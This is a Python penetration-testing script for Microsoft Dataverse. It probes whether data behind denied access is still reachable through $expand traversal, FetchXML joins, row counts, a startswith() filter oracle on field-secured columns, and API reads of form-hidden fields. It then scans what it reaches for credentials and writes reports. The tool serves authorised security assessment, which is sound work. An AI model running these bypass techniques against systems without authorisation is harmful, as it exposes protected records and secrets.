#!/usr/bin/env python3
"""
dv_bypass_check.py -- access control bypass testing                        READ-ONLY

Phase 6 of the methodology. A DENIED DIRECT READ IS NOT PROOF THAT DATA IS
UNREACHABLE. Dataverse enforces authorisation along several code paths, and
they do not always agree.

THE FOUR TESTS

  1. Relationship traversal ($expand)
     Table-level privileges are not consistently enforced across relationship
     traversal. A principal denied a direct read of a table can often retrieve
     the same columns by expanding the relationship FROM a related table it can
     read, because the authorisation check is applied to the request's PRIMARY
     table. For every denied table this finds a readable table that points at
     it and expands the navigation property.

  2. FetchXML link-entity
     FetchXML joins take a different enforcement path again, so a table that
     resists $expand may still yield to a link-entity query. Tested separately
     for exactly that reason.

  3. Aggregate and count inference
     FetchXML supports aggregate="true", and $count is often allowed where rows
     are not. Counts and sums over rows you cannot read individually are both a
     targeting aid and, for a sensitive table, sometimes a finding in themselves.

  4. Field-level security: projection versus filter
     Field-level security is enforced when a column is projected with $select.
     It is NOT always enforced when the same column is used as a $filter
     predicate. Where that is the case the value is recoverable one character at
     a time by observing whether a filtered request returns a row -- the same
     technique as a blind SQL injection, entirely within supported OData syntax.
     This script PROVES the oracle exists (a filter on a secured column changes
     the result set) and stops there. It does not extract the value: that is a
     deliberate decision, because extraction is slow, noisy and only confirms
     what the oracle already established.

  Plus: THE FORM IS NOT A CONTROL. Fields hidden or disabled on a form remain
  fully readable over the Web API, so the form definition is a map of what the
  interface BELIEVES is protected -- which makes it a shortlist of what to read
  directly. --forms retrieves systemforms and extracts those fields.

OUTPUT (in --out-dir)
  bypass_expand.csv        per denied table: which relationship was tried, from
                           which readable table, and what came back
  bypass_fetchxml.csv      link-entity results, with the query used
  bypass_counts.csv        row counts obtained for tables that denied a read
  bypass_fls.csv           secured columns where a filter behaves as an oracle
  form_hidden_fields.csv   fields the UI hides or disables, and whether the API
                           returns them anyway

EXAMPLES
  python3 dv_bypass_check.py --base-url https://host/Org --cookie-file session.cookie
  python3 dv_bypass_check.py --base-url https://host/Org --cookie-file s.cookie \\
      --forms --fetchxml --limit 25
"""

import argparse
import re
import sys
from xml.etree import ElementTree as ET

from dvcommon import (add_common_args, setup, finish, write_csv, write_json, status_word, api,
                      walk_for_secrets, record_id_of, load_json_if_exists, cell, quote,
                      access_state, error_message, get_with_select, CONFIDENCE_ORDER,
                      emit_report, report_page)
import dv_entities_check

SCRIPT = "bypass"


def load_inventory(ctx, args):
    inv = load_json_if_exists(ctx.path("entities.json"))
    if inv is None:
        print("[*] No entities.json -- building the inventory now (this is what "
              "dv_entities_check.py writes).")
        inv = dv_entities_check.build_inventory(ctx, threads=4, verbose=False)
        dv_entities_check.write_inventory(ctx, inv)
    return inv


RELATIONSHIP_SELECT = ("$select=SchemaName,ReferencingEntity,ReferencedEntity,"
                       "ReferencingAttribute,ReferencedAttribute,"
                       "ReferencedEntityNavigationPropertyName,"
                       "ReferencingEntityNavigationPropertyName")


def relationships_of(ctx, logical):
    """
    Every relationship touching this table, from BOTH metadata collections.

    Either direction can be a route in, and which collection a given
    relationship appears under depends on which side of it this table sits, so
    querying only one of them misses half the candidate pivots.
    """
    out = []
    seen = set()
    for collection in ("ManyToOneRelationships", "OneToManyRelationships"):
        res = ctx.http.get(api(ctx.base_url,
                               "EntityDefinitions(LogicalName='%s')/%s?%s"
                               % (quote(logical, safe=""), collection, RELATIONSHIP_SELECT)),
                           timeout=60)
        if res["status"] != 200 or not isinstance(res["body"], dict):
            continue
        for rel in res["body"].get("value", []) or []:
            key = (rel.get("SchemaName"), rel.get("ReferencingEntity"),
                   rel.get("ReferencedEntity"))
            if key in seen:
                continue
            seen.add(key)
            out.append(rel)
    return out


def test_expand(ctx, denied, readable_sets, limit):
    """
    For each denied table, find a readable table that references it and expand
    the navigation property from there.
    """
    print("\n[1/4] Relationship traversal ($expand) -- %d denied table(s), first %d"
          % (len(denied), limit))
    rows, secrets = [], []
    for d in denied[:limit]:
        logical = d["LogicalName"]
        rels = relationships_of(ctx, logical)
        attempted = False
        for rel in rels:
            # The referencing table is the one holding the lookup, so it is the
            # table we read FROM; the navigation property is on its side.
            src_logical = rel.get("ReferencingEntity")
            nav = rel.get("ReferencingEntityNavigationPropertyName")
            src_set = readable_sets.get(src_logical)
            if not src_set or not nav or src_logical == logical:
                continue
            attempted = True
            url = api(ctx.base_url, "%s?$top=3&$expand=%s" % (src_set, nav))
            res = ctx.http.get(url, timeout=60)
            got = []
            if res["status"] == 200 and isinstance(res["body"], dict):
                for rec in res["body"].get("value", []) or []:
                    nested = rec.get(nav)
                    if nested:
                        got.append(nested)
            leaked = bool(got)
            row = {"DeniedTable": logical, "ViaTable": src_logical, "ViaEntitySet": src_set,
                   "NavigationProperty": nav, "HTTPStatus": res["status"],
                   "DataReturned": leaked,
                   "Sample": cell(got[:2], 1500) if leaked else "",
                   "Note": "" if res["status"] == 200 else (error_message(res)
                                                            or status_word(res))[:160]}
            rows.append(row)
            if leaked:
                print("    [!] %s reachable via %s/$expand=%s" % (logical, src_set, nav))
                for nested in got:
                    secrets.extend(walk_for_secrets(nested, "expand:%s" % logical, logical))
                break
            else:
                print("        %-34s via %-26s HTTP %s, no data"
                      % (logical[:34], ("%s/%s" % (src_set, nav))[:26], res["status"]))
        if not attempted:
            rows.append({"DeniedTable": logical, "ViaTable": "", "ViaEntitySet": "",
                         "NavigationProperty": "", "HTTPStatus": "", "DataReturned": False,
                         "Sample": "",
                         "Note": "no readable table references this one" if rels
                                 else "no relationships readable"})
    return rows, secrets


def test_fetchxml(ctx, denied, readable_sets, limit):
    """
    FetchXML link-entity takes a different enforcement path from $expand, so a
    table that resisted the expand may still yield here.
    """
    print("\n[2/4] FetchXML link-entity -- a different enforcement path from $expand")
    rows, secrets = [], []
    for d in denied[:limit]:
        logical = d["LogicalName"]
        rels = relationships_of(ctx, logical)
        done = False
        for rel in rels:
            src_logical = rel.get("ReferencingEntity")
            src_set = readable_sets.get(src_logical)
            if not src_set or src_logical == logical:
                continue
            # The lookup column on the referencing table is the join key.
            attr = rel.get("ReferencingAttribute") or ""
            if not attr:
                schema = rel.get("SchemaName") or ""
                attr = schema.split("_")[-1] if schema else ""
            fetch = (
                '<fetch top="3"><entity name="%s">'
                '<link-entity name="%s" from="%s" to="%s" link-type="inner" alias="t">'
                '<all-attributes/></link-entity></entity></fetch>'
                % (src_logical, logical, d.get("PrimaryIdAttribute") or "%sid" % logical, attr))
            url = api(ctx.base_url, "%s?fetchXml=%s" % (src_set, quote(fetch, safe="")))
            res = ctx.http.get(url, timeout=60)
            got = []
            if res["status"] == 200 and isinstance(res["body"], dict):
                for rec in res["body"].get("value", []) or []:
                    aliased = {k: v for k, v in rec.items() if k.startswith("t.")}
                    if aliased:
                        got.append(aliased)
            leaked = bool(got)
            rows.append({"DeniedTable": logical, "ViaTable": src_logical,
                         "HTTPStatus": res["status"], "DataReturned": leaked,
                         "Sample": cell(got[:2], 1500) if leaked else "",
                         "FetchXml": fetch,
                         "Note": "" if res["status"] == 200
                                 else (error_message(res) or status_word(res))[:160]})
            if leaked:
                print("    [!] %s reachable via FetchXML link-entity from %s"
                      % (logical, src_logical))
                for g in got:
                    secrets.extend(walk_for_secrets(g, "fetchxml:%s" % logical, logical))
            else:
                print("        %-34s via %-22s HTTP %s"
                      % (logical[:34], src_logical[:22], res["status"]))
            done = True
            break
        if not done:
            rows.append({"DeniedTable": logical, "ViaTable": "", "HTTPStatus": "",
                         "DataReturned": False, "Sample": "", "FetchXml": "",
                         "Note": "no readable related table to join from"})
    return rows, secrets


def test_counts(ctx, denied, limit):
    """
    A count may be allowed where the rows are not. RetrieveTotalRecordCount is a
    separate code path from a filtered $count and is worth trying on its own.
    """
    print("\n[3/4] Count and aggregate inference on tables that denied a read")
    rows = []
    names = [d["LogicalName"] for d in denied[:limit]]
    if names:
        arg = ",".join("'%s'" % n for n in names)
        url = api(ctx.base_url, "RetrieveTotalRecordCount(EntityNames=[%s])"
                  % quote(arg, safe="',"))
        res = ctx.http.get(url, timeout=90)
        if res["status"] == 200 and isinstance(res["body"], dict):
            collection = (res["body"].get("EntityRecordCountCollection")
                          or res["body"].get("value") or {})
            pairs = collection.get("Values") or []
            keys = collection.get("Keys") or []
            got = dict(zip(keys, pairs)) if keys else {}
            for name in names:
                count = got.get(name)
                rows.append({"Table": name, "Method": "RetrieveTotalRecordCount",
                             "HTTPStatus": 200,
                             "RowCount": count if count is not None else "",
                             "Disclosed": count is not None})
                if count:
                    print("    [!] %-44s %s row(s) disclosed without read access"
                          % (name[:44], count))
        else:
            print("    RetrieveTotalRecordCount: %s" % status_word(res))
            for name in names:
                rows.append({"Table": name, "Method": "RetrieveTotalRecordCount",
                             "HTTPStatus": res["status"], "RowCount": "", "Disclosed": False})

    # $count=true&$top=0 as a second path.
    for d in denied[:limit]:
        eset = d.get("EntitySetName") or ""
        if not eset:
            continue
        res = ctx.http.get(api(ctx.base_url, "%s?$count=true&$top=0" % eset), timeout=45)
        count = None
        if res["status"] == 200 and isinstance(res["body"], dict):
            count = res["body"].get("@odata.count")
        rows.append({"Table": d["LogicalName"], "Method": "$count=true&$top=0",
                     "HTTPStatus": res["status"],
                     "RowCount": count if count is not None else "",
                     "Disclosed": count is not None})
        if count is not None:
            print("    [!] %-44s %s row(s) via $count on a denied table" % (eset[:44], count))
    return rows


def test_field_security(ctx, secured_columns, readable_sets, limit):
    """
    Proves whether a filter on a field-secured column behaves as an oracle.

    Three requests per column: project it (expect masked or denied), then filter
    on a predicate that cannot match, then one that must match. If the two
    filters return DIFFERENT result counts while projection is blocked, the
    filter is reaching the real value -- a blind oracle. The value is NOT then
    extracted; the oracle's existence is the finding.
    """
    print("\n[4/4] Field-level security: projection versus filter")
    if not secured_columns:
        print("    No field-secured columns are known. Run dv_entities_check.py first "
              "(it writes columns_secured.csv), or there are none.")
        return []

    rows = []
    for col in secured_columns[:limit]:
        entity, column = col["Entity"], col["Column"]
        eset = readable_sets.get(entity)
        if not eset:
            continue

        proj = ctx.http.get(api(ctx.base_url, "%s?$select=%s&$top=1" % (eset, column)),
                            timeout=45)
        projected = None
        if proj["status"] == 200 and isinstance(proj["body"], dict):
            vals = proj["body"].get("value") or []
            projected = vals[0].get(column) if vals else None

        def count_for(predicate):
            res = ctx.http.get(api(ctx.base_url, "%s?$count=true&$top=0&$filter=%s"
                                   % (eset, quote(predicate, safe="(),'"))), timeout=45)
            if res["status"] == 200 and isinstance(res["body"], dict):
                return res["body"].get("@odata.count"), res["status"]
            return None, res["status"]

        never, s1 = count_for("%s ne null" % column)
        impossible, s2 = count_for("startswith(%s,'zzzq')" % column)

        oracle = (never is not None and impossible is not None and never != impossible)
        masked = projected in (None, "", "*****")
        row = {"Entity": entity, "Column": column, "EntitySet": eset,
               "ProjectionStatus": proj["status"],
               "ProjectedValue": cell(projected, 80),
               "ProjectionMasked": masked,
               "FilterNotNullCount": never if never is not None else "",
               "FilterImpossibleCount": impossible if impossible is not None else "",
               "FilterStatus": "%s/%s" % (s1, s2),
               "OracleConfirmed": bool(oracle and masked)}
        rows.append(row)
        if row["OracleConfirmed"]:
            print("    [!] %s.%s -- projection is blocked but the FILTER discriminates "
                  "(%s vs %s rows)." % (entity, column, never, impossible))
            print("        The value is recoverable one character at a time through "
                  "startswith(). Not extracted here.")
        else:
            print("        %-40s projection=%s filter=%s"
                  % (("%s.%s" % (entity, column))[:40], proj["status"], row["FilterStatus"]))
    return rows


FORM_HIDDEN_RE = re.compile(r'visible="false"|disabled="true"', re.I)


def test_forms(ctx, limit):
    """
    Form definitions map what the interface believes is protected. Those fields
    remain fully readable over the API, so the list is a shortlist of what to
    read directly.
    """
    print("\n[*] Form definitions -- what the UI hides is not a control")
    res, _ = get_with_select(ctx.http, ctx.base_url, "systemforms",
                             ["name", "objecttypecode", "type", "formxml", "formid"],
                             query="$top=%d" % limit, max_pages=3, timeout=180)
    if res["status"] != 200:
        print("    %s" % status_word(res))
        return []

    rows = []
    for form in res.get("rows", []):
        xml = form.get("formxml") or ""
        if not xml:
            continue
        try:
            root = ET.fromstring(xml)
        except ET.ParseError:
            continue
        for control in root.iter("control"):
            datafield = control.get("datafieldname")
            if not datafield:
                continue
            disabled = (control.get("disabled") or "").lower() == "true"
            hidden = (control.get("visible") or "").lower() == "false"
            if not (disabled or hidden):
                continue
            rows.append({"Entity": form.get("objecttypecode") or "", "Form": form.get("name"),
                         "Field": datafield,
                         "Hidden": hidden, "Disabled": disabled,
                         "ApiReadable": "", "Note": ""})

    # Does the API return them anyway? Almost always yes; proving it is the point.
    by_entity = {}
    for r in rows:
        by_entity.setdefault(r["Entity"], set()).add(r["Field"])
    inv = load_json_if_exists(ctx.path("entities.json")) or []
    sets = {e["LogicalName"]: e.get("EntitySetName") for e in inv if e.get("LogicalName")}
    for entity, fields in list(by_entity.items())[:20]:
        eset = sets.get(entity)
        if not eset:
            continue
        probe, _ = get_with_select(ctx.http, ctx.base_url, eset, sorted(fields)[:25],
                                   query="$top=1", max_pages=1)
        readable = probe["status"] == 200
        for r in rows:
            if r["Entity"] == entity:
                r["ApiReadable"] = readable
                r["Note"] = "" if readable else status_word(probe)
        if readable:
            print("    [!] %-30s %d UI-hidden field(s) ARE returned by the API"
                  % (entity[:30], len(fields)))
    print("    %d hidden or disabled field(s) across %d form(s)"
          % (len(rows), len({r["Form"] for r in rows})))
    return rows


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    add_common_args(ap)
    c = ap.add_argument_group("checks")
    c.add_argument("--limit", type=int, default=15, metavar="N",
                   help="Denied tables to attempt per technique (default: 15)")
    c.add_argument("--fetchxml", action="store_true",
                   help="Also try FetchXML link-entity joins")
    c.add_argument("--forms", action="store_true",
                   help="Retrieve form definitions and list hidden/disabled fields")
    c.add_argument("--form-limit", type=int, default=200, metavar="N",
                   help="Forms to retrieve (default: 200)")
    c.add_argument("--skip-counts", action="store_true", help="Skip count inference")
    c.add_argument("--skip-fls", action="store_true",
                   help="Skip the field-level-security filter oracle")
    args = ap.parse_args()

    ctx = setup(args, "Dataverse access control bypass testing")

    inv = load_inventory(ctx, args)
    denied = [e for e in inv if e.get("Access") == "DENIED" and e.get("LogicalName")]
    readable_sets = {e["LogicalName"]: e["EntitySetName"] for e in inv
                     if e.get("Access") == "ACCESSIBLE" and e.get("EntitySetName")}
    print("\n[*] %d denied table(s), %d readable table(s) to pivot from"
          % (len(denied), len(readable_sets)))
    if not denied:
        print("    Nothing was denied, so there is no traversal to attempt. Note that this")
        print("    says the identity reads everything -- not that the controls are sound.")
    if not readable_sets:
        print("    [!] No readable table to pivot FROM, so traversal cannot be tested at all.")

    secrets = []
    expand_rows = []
    fetch_rows = []
    if denied and readable_sets:
        expand_rows, s = test_expand(ctx, denied, readable_sets, args.limit)
        secrets += s
        if args.fetchxml:
            fetch_rows, s = test_fetchxml(ctx, denied, readable_sets, args.limit)
            secrets += s
        else:
            print("\n[2/4] FetchXML link-entity -- skipped (pass --fetchxml). It is a DIFFERENT")
            print("      enforcement path, so skipping it leaves that path untested.")

    count_rows = []
    if denied and not args.skip_counts:
        count_rows = test_counts(ctx, denied, args.limit)

    fls_rows = []
    if not args.skip_fls:
        secured = []
        import csv as _csv
        path = ctx.path("columns_secured.csv")
        try:
            with open(path) as f:
                secured = list(_csv.DictReader(f))
        except OSError:
            pass
        fls_rows = test_field_security(ctx, secured, readable_sets, args.limit)

    form_rows = []
    if args.forms:
        form_rows = test_forms(ctx, args.form_limit)

    # ---- outputs ----------------------------------------------------------
    if expand_rows:
        write_csv(expand_rows, ctx.path("bypass_expand.csv"),
                  ["DeniedTable", "ViaTable", "ViaEntitySet", "NavigationProperty",
                   "HTTPStatus", "DataReturned", "Sample", "Note"])
    if fetch_rows:
        write_csv(fetch_rows, ctx.path("bypass_fetchxml.csv"),
                  ["DeniedTable", "ViaTable", "HTTPStatus", "DataReturned", "Sample",
                   "FetchXml", "Note"])
    if count_rows:
        write_csv(count_rows, ctx.path("bypass_counts.csv"),
                  ["Table", "Method", "HTTPStatus", "RowCount", "Disclosed"])
    if fls_rows:
        write_csv(fls_rows, ctx.path("bypass_fls.csv"),
                  ["Entity", "Column", "EntitySet", "ProjectionStatus", "ProjectedValue",
                   "ProjectionMasked", "FilterNotNullCount", "FilterImpossibleCount",
                   "FilterStatus", "OracleConfirmed"])
    if form_rows:
        write_csv(form_rows, ctx.path("form_hidden_fields.csv"),
                  ["Entity", "Form", "Field", "Hidden", "Disabled", "ApiReadable", "Note"])
    if secrets:
        write_csv([{"Source": h["Source"], "Field": h["Field"], "Confidence": h["Confidence"],
                    "Rule": h["Rule"], "Evidence": cell(h["Evidence"], 600)} for h in secrets],
                  ctx.path("bypass_secrets.csv"),
                  ["Source", "Field", "Confidence", "Rule", "Evidence"])

    # ---- summary -----------------------------------------------------------
    print("\n" + "=" * 78)
    print("SUMMARY")
    print("=" * 78)
    leaked_expand = [r for r in expand_rows if r["DataReturned"]]
    leaked_fetch = [r for r in fetch_rows if r["DataReturned"]]
    disclosed = [r for r in count_rows if r["Disclosed"] and r["RowCount"]]
    oracles = [r for r in fls_rows if r["OracleConfirmed"]]

    if leaked_expand:
        print("  [!] %d table(s) that DENIED a direct read were reachable through $expand:"
              % len(leaked_expand))
        for r in leaked_expand:
            print("      %-34s via %s/$expand=%s"
                  % (r["DeniedTable"][:34], r["ViaEntitySet"], r["NavigationProperty"]))
        print("      The table-level privilege is enforced on the primary table of the request")
        print("      but not across the traversal. The denial is not an access control.")
    if leaked_fetch:
        print("\n  [!] %d table(s) reachable through a FetchXML link-entity:" % len(leaked_fetch))
        for r in leaked_fetch:
            print("      %-34s via %s" % (r["DeniedTable"][:34], r["ViaTable"]))
    if disclosed:
        print("\n  [!] Row counts disclosed for %d table(s) that denied a read:" % len(disclosed))
        for r in disclosed[:10]:
            print("      %-40s %s row(s) (%s)" % (r["Table"][:40], r["RowCount"], r["Method"]))
    if oracles:
        print("\n  [!] %d field-secured column(s) behave as a blind oracle under $filter:"
              % len(oracles))
        for r in oracles:
            print("      %s.%s" % (r["Entity"], r["Column"]))
        print("      Projection is blocked, the filter is not. The value is recoverable one")
        print("      character at a time within supported OData syntax. NOT extracted here.")

    api_readable_forms = [r for r in form_rows if r["ApiReadable"] is True]
    if api_readable_forms:
        print("\n  [!] %d field(s) hidden or disabled on a form are returned by the API anyway,"
              % len(api_readable_forms))
        print("      across %d table(s). The form is a map of what the interface believes is"
              % len({r["Entity"] for r in api_readable_forms}))
        print("      protected -- treat it as a shortlist, not as a control.")

    if not (leaked_expand or leaked_fetch or disclosed or oracles):
        print("  No bypass succeeded on the paths tested.")
        if not args.fetchxml:
            print("  NOTE: FetchXML was not tested (--fetchxml), and it is a different")
            print("  enforcement path. This is a coverage gap, not a clean result.")

    print("\n  Largest remaining category, and it is invisible to enumeration: what does the UI")
    print("  prevent that the API does not? Business rules, form scripts and client-side")
    print("  validation do not exist for an API caller.")

    @report_page("Access control bypass", SCRIPT,
                 "A denied direct read is not proof that data is unreachable")
    def page(ctx, rep):
        rep.meta("Target", ctx.base_url, mono=True)
        rep.meta("Denied tables", len(denied))
        rep.meta("Readable tables to pivot from", len(readable_sets))
        rep.meta("Attempted per technique", min(args.limit, len(denied)))

        rep.kpi("Denied tables", len(denied))
        rep.kpi("Reached via $expand", len(leaked_expand),
                tone="CRITICAL" if leaked_expand else "PASS")
        rep.kpi("Reached via FetchXML", len(leaked_fetch),
                tone="CRITICAL" if leaked_fetch else None)
        rep.kpi("Counts disclosed", len(disclosed), tone="MEDIUM" if disclosed else None)
        rep.kpi("Filter oracles", len(oracles), tone="HIGH" if oracles else None)

        rep.callout("LOW", "Why a denial is not an access control",
                    "Dataverse enforces authorisation along several code paths and they do "
                    "not always agree. The table-level check is applied to the PRIMARY table "
                    "of a request, so expanding a relationship from a readable table can "
                    "return columns that a direct read refuses. FetchXML joins take a "
                    "different path again, which is why both are tested.")

        if leaked_expand:
            rep.callout("HIGH", "%d table(s) that denied a direct read were reachable through "
                        "$expand" % len(leaked_expand),
                        "The denial on these tables is not protecting the data.",
                        ["%s via %s/$expand=%s" % (r["DeniedTable"], r["ViaEntitySet"],
                                                   r["NavigationProperty"])
                         for r in leaked_expand])
        if leaked_fetch:
            rep.callout("HIGH", "%d table(s) reachable through a FetchXML link-entity"
                        % len(leaked_fetch),
                        "A different enforcement path from $expand, so a table can resist one "
                        "and yield to the other.",
                        ["%s via %s" % (r["DeniedTable"], r["ViaTable"])
                         for r in leaked_fetch])
        if disclosed:
            rep.callout("MEDIUM", "Row counts disclosed for %d table(s) that denied a read"
                        % len(disclosed),
                        "A count is both a targeting aid and, for a sensitive table, "
                        "sometimes a finding in itself.",
                        ["%s -- %s row(s) via %s" % (r["Table"], r["RowCount"], r["Method"])
                         for r in disclosed])
        if oracles:
            rep.callout("HIGH", "%d field-secured column(s) behave as a blind oracle under "
                        "$filter" % len(oracles),
                        "Field-level security is enforced when the column is projected with "
                        "$select but not when it is used as a $filter predicate. The value is "
                        "recoverable one character at a time through startswith(), entirely "
                        "within supported OData syntax -- the same technique as a blind SQL "
                        "injection. This script proves the oracle exists and deliberately "
                        "does not extract the value.",
                        ["%s.%s" % (r["Entity"], r["Column"]) for r in oracles])
        if api_readable_forms:
            rep.callout("MEDIUM", "%d UI-hidden field(s) are returned by the API anyway"
                        % len(api_readable_forms),
                        "Fields hidden or disabled on a form remain fully readable over the "
                        "Web API, so the form definition is a map of what the interface "
                        "BELIEVES is protected -- a shortlist of what to read directly, not a "
                        "control.")
        if not (leaked_expand or leaked_fetch or disclosed or oracles):
            rep.callout("PASS", "No bypass succeeded on the paths tested",
                        "Read that together with the coverage gaps below: a path not tested "
                        "is not a path that held.")

        if expand_rows:
            rep.section("Relationship traversal attempts",
                        rep.table(expand_rows, ["DeniedTable", "ViaTable", "ViaEntitySet",
                                                "NavigationProperty", "HTTPStatus",
                                                "DataReturned", "Sample", "Note"],
                                  pill_columns=("DataReturned",),
                                  wrap_columns=("Sample", "Note")),
                        count="%d attempt(s)" % len(expand_rows))
        if fetch_rows:
            rep.section("FetchXML link-entity attempts",
                        rep.table(fetch_rows, ["DeniedTable", "ViaTable", "HTTPStatus",
                                               "DataReturned", "Sample", "FetchXml", "Note"],
                                  pill_columns=("DataReturned",),
                                  wrap_columns=("Sample", "FetchXml", "Note")),
                        count="%d attempt(s)" % len(fetch_rows), open_by_default=False)
        if count_rows:
            rep.section("Count and aggregate inference",
                        rep.table(count_rows, ["Table", "Method", "HTTPStatus", "RowCount",
                                               "Disclosed"],
                                  pill_columns=("Disclosed",)),
                        count="%d probe(s)" % len(count_rows), open_by_default=False)
        if fls_rows:
            rep.section("Field-level security: projection versus filter",
                        rep.table(fls_rows, ["Entity", "Column", "ProjectionStatus",
                                             "ProjectedValue", "ProjectionMasked",
                                             "FilterNotNullCount", "FilterImpossibleCount",
                                             "OracleConfirmed"],
                                  pill_columns=("OracleConfirmed",)),
                        count="%d column(s)" % len(fls_rows))
        if form_rows:
            rep.section("Fields the interface hides or disables",
                        rep.table(form_rows, ["Entity", "Form", "Field", "Hidden", "Disabled",
                                              "ApiReadable", "Note"],
                                  pill_columns=("ApiReadable",)),
                        count="%d field(s)" % len(form_rows), open_by_default=False)
        if secrets:
            rep.section("Credential material in traversed data",
                        rep.table([{"Source": h["Source"], "Field": h["Field"],
                                    "Confidence": h["Confidence"], "Rule": h["Rule"],
                                    "Evidence": h["Evidence"][:400]} for h in secrets],
                                  ["Source", "Field", "Confidence", "Rule", "Evidence"],
                                  pill_columns=("Confidence",),
                                  wrap_columns=("Evidence", "Rule")),
                        count="%d observation(s)" % len(secrets))

        if not args.fetchxml:
            rep.limits("FetchXML link-entity joins were not tested (--fetchxml). That is a "
                       "DIFFERENT enforcement path from $expand, so skipping it leaves that "
                       "path untested rather than verified.")
        if not args.forms:
            rep.limits("Form definitions were not retrieved (--forms), so this report cannot "
                       "say which fields the interface believes are protected.")
        if args.skip_fls or not fls_rows:
            rep.limits("The field-security filter oracle was not tested, or no field-secured "
                       "columns were known. Run dv_entities_check.py first so it can "
                       "read columns_secured.csv.")
        if args.skip_counts:
            rep.limits("Count inference was skipped (--skip-counts).")
        if len(denied) > args.limit:
            rep.limits("%d denied table(s) were beyond --limit %d and were not attempted."
                       % (len(denied) - args.limit, args.limit))
        if oracles:
            rep.limits("Where an oracle was confirmed, the secured value was NOT extracted. "
                       "Extraction is slow and noisy and only confirms what the oracle has "
                       "already established.")
        rep.limits("The largest category of genuine findings in a model-driven application is "
                   "invisible to enumeration altogether: what does the UI prevent that the "
                   "API does not? Business rules, form scripts and client-side validation do "
                   "not exist for an API caller.")

    emit_report(ctx, page)
    finish(ctx, SCRIPT)


if __name__ == "__main__":
    main()
